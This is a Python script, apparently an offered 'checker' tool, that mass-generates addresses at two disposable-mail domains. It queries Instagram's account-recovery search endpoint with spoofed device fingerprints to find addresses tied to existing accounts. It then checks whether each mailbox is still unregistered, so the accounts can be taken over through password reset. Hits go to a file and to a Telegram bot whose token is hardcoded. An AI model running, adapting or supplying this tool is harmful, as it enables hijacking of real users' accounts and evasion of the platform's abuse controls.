import requests
from datetime import datetime
import time
import sys
import os
import random
import secrets
import uuid
import json
import base64
from threading import Thread, Lock
import threading
import queue
import re
from requests.adapters import HTTPAdapter

def clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')

def get_uptime():
    elapsed = int(time.time() - START_TIME)
    h = elapsed // 3600
    m = (elapsed % 3600) // 60
    s = elapsed % 60
    return f"{h:02d}ʜ {m:02d}ᴍ {s:02d}ꜱ"

def gen_username():
    letters = 'abcdefghijklmnopqrstuvwxyz'
    length = random.randint(6, 7)
    return ''.join(random.choices(letters, k=length))

W = '\033[1;97m'
RESET = '\033[0m'

# --- ADD YOUR TELEGRAM DETAILS HERE ---
bot_token = "8802003225:AAEVoQSs5WSyGmFk2eLfTgUz1KdbkzwGJdQ"
chat_id = "8454919585"
# --------------------------------------

mode = "3"
hits = 0
bad = 0
checked = 0
running = False
START_TIME = time.time()

file_lock = Lock()
telegram_lock = Lock()
counter_lock = Lock()
print_lock = Lock()
hit_queue_file = queue.Queue()
hit_queue_tg = queue.Queue()

thread_local = threading.local()

def get_session():
    if not hasattr(thread_local, 'session'):
        s = requests.Session()
        adapter = HTTPAdapter(pool_connections=4, pool_maxsize=4, max_retries=0)
        s.mount('https://', adapter)
        thread_local.session = s
    return thread_local.session

FOLLOWER_RE = re.compile(r'"follower_count"\s*:\s*"?(\d+)"?')

MANUFACTURERS = [
    "samsung", "Google", "Xiaomi", "OnePlus", "Nothing", "HUAWEI", "OPPO", "vivo",
    "realme", "motorola", "Sony", "Nokia", "LG", "HTC", "ASUS", "ZTE", "Lenovo",
    "TCL", "Honor", "Infinix", "Tecno", "itel", "POCO", "Redmi", "Meizu", "BlackBerry",
    "Alcatel", "Sharp", "Panasonic", "Micromax", "Lava", "Karbonn", "Wiko", "Fairphone",
    "CAT", "Doogee", "Ulefone", "Umidigi", "Blackview", "Oukitel", "Cubot", "Elephone",
    "LeEco", "Coolpad", "Gionee", "Vsmart", "Bkav", "Archos", "Essential", "Razer",
    "Vertu", "Turing", "Punkt", "Crosscall", "AGM", "Wiko", "Apple", "iPhone", "iPad"
]

MODELS = [
    "SM-G973F", "Pixel 7", "M2102J20SG", "ONEPLUS A6003", "A063",
    "SM-G991B", "SM-G996B", "SM-G998B", "SM-S901B", "SM-S906B", "SM-S908B",
    "SM-A525F", "SM-A725F", "SM-A336B", "SM-A536B", "SM-A736B",
    "SM-N986B", "SM-N981B", "SM-F926B", "SM-F711B",
    "Pixel 4", "Pixel 4a", "Pixel 5", "Pixel 5a", "Pixel 6", "Pixel 6a", "Pixel 6 Pro",
    "Pixel 7a", "Pixel 7 Pro", "Pixel 8", "Pixel 8 Pro", "Pixel 8a",
    "Nexus 5", "Nexus 6", "Nexus 5X", "Nexus 6P",
    "M2101K7AG", "M2101K6G", "M2103K19G", "2201117TY", "2201123G",
    "Redmi Note 10", "Redmi Note 11", "Redmi Note 12", "Redmi 9", "Redmi 10",
    "POCO X3", "POCO X4", "POCO F3", "POCO F4", "POCO M3", "POCO M4",
    "Mi 10", "Mi 11", "Mi 12", "Mi 13", "Mi Mix 4",
    "ONEPLUS A5000", "ONEPLUS A5010", "ONEPLUS A6000", "ONEPLUS A6010",
    "IN2023", "IN2025", "LE2101", "LE2121", "CPH2451", "CPH2449",
    "M2007J3SY", "M2007J3SG", "M2012K11AG", "M2102K1AC",
    "V2027", "V2045", "V2109", "V2130", "V2145", "V2204", "V2230",
    "RMX2001", "RMX1921", "RMX1971", "RMX1992", "RMX2002", "RMX2061",
    "CPH2001", "CPH2015", "CPH2083", "CPH2173", "CPH2185",
    "moto g(30)", "moto g(50)", "moto g(60)", "moto g power", "moto edge 20",
    "XQ-AT51", "XQ-AT52", "XQ-BC72", "XQ-CT54", "XQ-DQ54",
    "Nokia 7.2", "Nokia 8.3", "Nokia G20", "Nokia X20", "Nokia 5.4",
    "LM-G900", "LM-V600", "LM-G910",
    "HTC U11", "HTC U12+", "HTC Desire 20+",
    "ASUS_I001DA", "ASUS_I002D", "ASUS_I005DA", "ASUS_I006D",
    "ZTE A2020", "ZTE Blade 20", "ZTE Axon 30",
    "Lenovo K14", "Lenovo Z6", "Lenovo Tab P11",
    "TCL 20", "TCL 20 Pro", "TCL 30",
    "ANY-LX1", "ANY-LX2", "ANY-LX3", "BVL-N49", "BVL-NX1",
    "Infinix X6815", "Infinix X6817", "Infinix X688", "Infinix X690",
    "TECNO KE5", "TECNO KI5", "TECNO KG5", "TECNO KD7",
    "itel A661L", "itel L6006", "itel P661L",
    "iPhone 6", "iPhone 6 Plus", "iPhone 6s", "iPhone 6s Plus",
    "iPhone 7", "iPhone 7 Plus", "iPhone 8", "iPhone 8 Plus",
    "iPhone X", "iPhone XR", "iPhone XS", "iPhone XS Max",
    "iPhone 11", "iPhone 11 Pro", "iPhone 11 Pro Max",
    "iPhone 12", "iPhone 12 mini", "iPhone 12 Pro", "iPhone 12 Pro Max",
    "iPhone 13", "iPhone 13 mini", "iPhone 13 Pro", "iPhone 13 Pro Max",
    "iPhone 14", "iPhone 14 Plus", "iPhone 14 Pro", "iPhone 14 Pro Max",
    "iPhone 15", "iPhone 15 Plus", "iPhone 15 Pro", "iPhone 15 Pro Max",
    "iPad 9", "iPad 10", "iPad Air 4", "iPad Air 5", "iPad Pro 11", "iPad Pro 12.9",
    "Galaxy Tab S7", "Galaxy Tab S8", "Galaxy Tab S9", "Galaxy Tab A8",
    "Xiaomi Pad 5", "Xiaomi Pad 6", "Lenovo Tab M10", "Lenovo Tab P12"
]

DENSITIES = ["160", "240", "280", "320", "360", "400", "420", "440", "450", "480", "520", "560", "640"]
RESOLUTIONS = [
    "480x800", "540x960", "720x1280", "720x1440", "720x1520", "720x1600",
    "750x1334", "828x1792", "1080x1920", "1080x2160", "1080x2280", "1080x2340",
    "1080x2400", "1080x2520", "1125x2436", "1170x2532", "1179x2556",
    "1242x2208", "1242x2688", "1284x2778", "1290x2796", "1440x2560",
    "1440x2960", "1440x3040", "1440x3088", "1440x3200", "1600x2560",
    "1644x2360", "1668x2224", "1668x2388", "2048x1536", "2048x2732",
    "2560x1600", "2732x2048"
]

ANDROID_VERSIONS = ["8", "9", "10", "11", "12", "13", "14", "15"]
IG_VERSIONS = [180, 190, 200, 210, 220, 230, 240, 250, 260, 270, 280, 290, 300, 310, 320, 330, 340, 350]
TIMEZONES = [0, 60, 120, 180, 240, 300, 330, 360, 420, 480, 540, 570, 600, 660, 720]
BLOKS_VER = "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b"

# ── NEW FUNCTION: Check if the mail provider allows claiming this email ──
def is_mail_untaken(email):
    """Returns True if the mailbox does NOT exist (meaning you can register it)."""
    domain = email.split('@')[1]
    try:
        if domain == 'telegmail.com':
            # Telegmail API: 404 means the inbox does not exist (untaken)
            r = requests.get(f"https://api.telegmail.com/v1/mailboxes/{email}", timeout=5)
            return r.status_code == 404
        elif domain == 'hi2.in':
            # Hi2.in API: 404 means the inbox does not exist (untaken)
            r = requests.get(f"https://api.hi2.in/v1/mailboxes/{email}", timeout=5)
            return r.status_code == 404
    except Exception:
        # If the API request fails, default to False to avoid sending dead hits
        return False
    return False

def check_email(email):
    url = "https://i.instagram.com/api/v1/bloks/async_action/com.bloks.www.caa.ar.search.async/"

    device_id = str(uuid.uuid4())
    family_device_id = str(uuid.uuid4())
    android_id = "android-" + secrets.token_hex(8)

    manufacturer = random.choice(MANUFACTURERS)
    model = random.choice(MODELS)
    density = random.choice(DENSITIES)
    resolution = random.choice(RESOLUTIONS)
    android_ver = random.choice(ANDROID_VERSIONS)
    ig_ver = random.choice(IG_VERSIONS)

    user_agent = (
        f"Instagram {ig_ver}.0.0.{random.randint(10, 99)} Android "
        f"({android_ver}; {density}dpi; {resolution}; {manufacturer}; {model}; en_US)"
    )

    timezone_offset = str(random.choice(TIMEZONES))

    payload = {
        'params': json.dumps({
            "client_input_params": {
                "aac": json.dumps({
                    "aac_init_timestamp": int(time.time()),
                    "aacjid": str(uuid.uuid4()),
                    "aaccs": secrets.token_urlsafe(32)
                }),
                "flash_call_permissions_status": {
                    "READ_PHONE_STATE": "PERMANENTLY_DENIED",
                    "READ_CALL_LOG": "DENIED",
                    "ANSWER_PHONE_CALLS": "DENIED"
                },
                "was_headers_prefill_available": 0,
                "network_bssid": None,
                "sfdid": "",
                "fetched_email_token_list": {},
                "search_query": email,
                "auth_secure_device_id": "",
                "ig_oauth_token": [],
                "cloud_trust_token": None,
                "was_headers_prefill_used": 0,
                "sso_accounts_auth_data": [],
                "encrypted_msisdn": "",
                "device_network_info": None,
                "text_input_id": f"akyuf0:{random.randint(50, 70)}",
                "zero_balance_state": None,
                "android_build_type": "release",
                "accounts_list": [],
                "is_oauth_without_permission": 0,
                "ig_android_qe_device_id": device_id,
                "gms_incoming_call_retriever_eligibility": "client_not_supported",
                "search_screen_type": "email_or_username",
                "is_whatsapp_installed": 1,
                "lois_settings": {"lois_token": ""},
                "ig_vetted_device_nonce": None,
                "headers_infra_flow_id": "",
                "fetched_email_list": []
            },
            "server_params": {
                "event_request_id": str(uuid.uuid4()),
                "is_from_logged_out": 0,
                "layered_homepage_experiment_group": None,
                "device_id": android_id,
                "login_surface": "login_home",
                "waterfall_id": str(uuid.uuid4()),
                "INTERNAL__latency_qpl_instance_id": random.uniform(6.3e13, 6.5e13),
                "is_platform_login": 0,
                "context_data": "",
                "login_entry_point": "logged_out",
                "INTERNAL__latency_qpl_marker_id": 36707139,
                "family_device_id": family_device_id,
                "offline_experiment_group": "caa_iteration_v3_perf_ig_4",
                "access_flow_version": "pre_mt_behavior",
                "is_from_logged_in_switcher": 0,
                "qe_device_id": device_id
            }
        }),
        'bk_client_context': json.dumps({
            "bloks_version": BLOKS_VER,
            "styles_id": "instagram"
        }),
        'bloks_versioning_id': BLOKS_VER
    }

    headers = {
        'User-Agent': user_agent,
        'accept-language': 'en-IN, en-US',
        'x-bloks-version-id': BLOKS_VER,
        'x-fb-friendly-name': 'IgApi: bloks/async_action/com.bloks.www.caa.ar.search.async/',
        'x-ig-android-id': android_id,
        'x-ig-app-id': '567067343352427',
        'x-ig-app-locale': 'en_IN',
        'x-ig-device-id': device_id,
        'x-ig-family-device-id': family_device_id,
        'x-ig-timezone-offset': timezone_offset,
        'x-mid': base64.urlsafe_b64encode(secrets.token_bytes(18)).decode().rstrip('='),
        'x-pigeon-rawclienttime': str(time.time()),
        'x-pigeon-session-id': f'UFS-{uuid.uuid4()}-0',
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8'
    }

    try:
        resp = get_session().post(url, data=payload, headers=headers, timeout=6)
        text = resp.text
        lower = text.lower()
        email_lower = email.lower()

        has_profile = any(k in lower for k in [
            '"user_id"', '"pk"', '"username"', '"full_name"',
            '"profile_pic_url"', '"is_private"', '"is_verified"',
            '"follower_count"', '"account_type"'
        ])
        has_email = email_lower in lower

        followers = 0
        try:
            m = FOLLOWER_RE.search(text)
            if m:
                followers = int(m.group(1))
        except Exception:
            followers = 0

        if has_profile and has_email:
            return (True, followers)
        if has_email and len(text) > 2000:
            return (True, followers)
        return (False, 0)
    except Exception:
        return (False, 0)

def draw_ui():
    clear_screen()
    print(f"""{W}ᴛᴏᴏʟ ʙʏ - 𝐌ᴀʏᴜ
━━━━━━━━━━━━━━━━━━━━━━
{W}𝐇ɪᴛꜱ: {hits:04d}  𝐁ᴀᴅ: {bad:04d}  𝐂ʜᴇᴄᴋᴇᴅ: {checked:06d}

{W}@𝐇ᴇʏ𝐌ᴀʏᴜ | @𝐦𝐚ʏ𝐮xᴘʏᴛʜᴏɴ             ⏱ 𝐔ᴘᴛɪᴍᴇ: {get_uptime()}{RESET}
""")
    sys.stdout.flush()

def draw_menu():
    clear_screen()
    print(f"""{W}
━━━━━━━━━━━━━━━━━━━━━━
[1] 𝐇ɪ𝟸
[2] 𝐓ᴇʟᴇɢᴍᴀɪʟ
[3] 𝐁ᴏᴛʜ (𝐑ᴇᴄᴏᴍᴍᴇɴᴅᴇᴅ)
━━━━━━━━━━━━━━━━━━━━━━

𝐒ᴇʟᴇᴄᴛ ➤ {RESET}""", end="")
    sys.stdout.flush()

def send_telegram(email, followers):
    text = f"""
ᴛᴏᴏʟ ʙʏ - Hᴇʀᴏ
━━━━━━━━━━━━━━━━━━━
💌  ᴍᴀɪʟ     {email}
━━━━━━━━━━━━━━━━━━━
"""
    url = f"https://api.telegram.org/bot{bot_token}/sendMessage"
    data = {'chat_id': chat_id, 'text': text}
    with telegram_lock:
        for _ in range(5):
            try:
                r = requests.post(url, data=data, timeout=20)
                if r.status_code == 200 and r.json().get('ok'):
                    return
            except Exception:
                pass
            time.sleep(1)

def file_writer():
    buffer = []
    while True:
        try:
            item = hit_queue_file.get(timeout=0.5)
        except queue.Empty:
            if buffer:
                with file_lock:
                    try:
                        with open('/sdcard/Mayu-Hits.txt', 'a', encoding='utf-8') as f:
                            f.write('\n'.join(buffer) + '\n')
                            f.flush()
                            os.fsync(f.fileno())
                    except Exception:
                        pass
                buffer = []
            continue
        buffer.append(item)
        if len(buffer) >= 20:
            with file_lock:
                try:
                    with open('/sdcard/Mayu-Hits.txt', 'a', encoding='utf-8') as f:
                        f.write('\n'.join(buffer) + '\n')
                        f.flush()
                        os.fsync(f.fileno())
                except Exception:
                    pass
            buffer = []

def telegram_sender():
    while True:
        try:
            email, followers = hit_queue_tg.get()
        except Exception:
            continue
        send_telegram(email, followers)
        time.sleep(0.05)

def redraw_thread():
    while True:
        time.sleep(5)
        if running:
            draw_ui()

def worker(selected_mode):
    global hits, bad, checked
    while True:
        username = gen_username()

        if selected_mode == '1':
            domain = '@hi2.in'
        elif selected_mode == '2':
            domain = '@telegmail.com'
        else:
            domain = random.choice(['@hi2.in', '@telegmail.com'])

        email = f'{username}{domain}'

        with counter_lock:
            checked += 1

        is_hit, followers = check_email(email)

        if is_hit:
            # NEW: Only count it as a final HIT if the mail is UNTAKEN (claimable)
            if is_mail_untaken(email):
                with counter_lock:
                    hits += 1
                with print_lock:
                    print(f'{W}HİT | {email} | 👥 {followers}{RESET}')

                file_entry = f"""
ᴛᴏᴏʟ ʙʏ - Hᴇʀᴏ
━━━━━━━━━━━━━━━━━━━
💌  ᴍᴀɪʟ     {email}
━━━━━━━━━━━━━━━━━━━
"""
                hit_queue_file.put(file_entry)
                hit_queue_tg.put((email, followers))
            else:
                # It's on IG, but the mail provider says it's already claimed
                with counter_lock:
                    bad += 1
        else:
            with counter_lock:
                bad += 1

if __name__ == '__main__':
    clear_screen()
    running = True

    Thread(target=file_writer, daemon=True).start()
    Thread(target=telegram_sender, daemon=True).start()
    Thread(target=redraw_thread, daemon=True).start()

    for _ in range(10):
        Thread(target=worker, args=(mode,), daemon=True).start()

    draw_ui()

    while True:
        time.sleep(12)
